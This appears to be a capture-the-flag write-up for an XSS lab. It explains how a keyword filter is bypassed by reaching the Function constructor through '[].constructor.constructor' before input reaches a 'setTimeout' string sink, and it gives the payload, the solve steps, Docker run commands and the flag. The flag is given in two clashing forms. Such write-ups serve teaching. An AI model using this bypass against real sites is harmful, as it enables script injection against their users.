# Support Preview Console Writeup

## Summary

The challenge is a small XSS lab. The page filters common XSS payloads such as tags, event handlers, `javascript:`, `eval`, and `Function`, then sends the remaining expression to a browser sink.

The intended payload is:

```js
[].constructor.constructor(alert(1))()
```

Flag:

```text
CTF{constructor_chain_preview_xss}
```

## Vulnerability

The vulnerable behavior is in the ticket preview flow. The server rejects obvious strings like:

```text
<script>
onerror
javascript:
eval(
Function(
```

But the accepted expression is later passed to:

```js
setTimeout(expression, 0);
```

When the first argument to `setTimeout` is a string, the browser evaluates it as JavaScript.

## Why The Payload Works

The filter blocks the literal word `Function`, but JavaScript objects expose constructors through their prototype chain.

For an empty array:

```js
[].constructor
```

returns:

```js
Array
```

Then:

```js
[].constructor.constructor
```

returns:

```js
Function
```

So this payload reaches the `Function` constructor without writing `Function` directly:

```js
[].constructor.constructor(alert(1))()
```

`alert(1)` is evaluated while building the argument, so the alert fires and the preview script marks the challenge as solved.

## Solve Steps

1. Open the challenge.
2. Submit:

```js
[].constructor.constructor(alert(1))()
```

3. Accept the alert.
4. The page refreshes and shows:

```text
FLAG: 0xV01D{constructor_chain_preview_xss}
```

## Docker

Build:

```bash
docker build -t hard-xss .
```

Run:

```bash
docker run --rm -p 8089:80 hard-xss
```

Open:

```text
http://localhost:8089
```
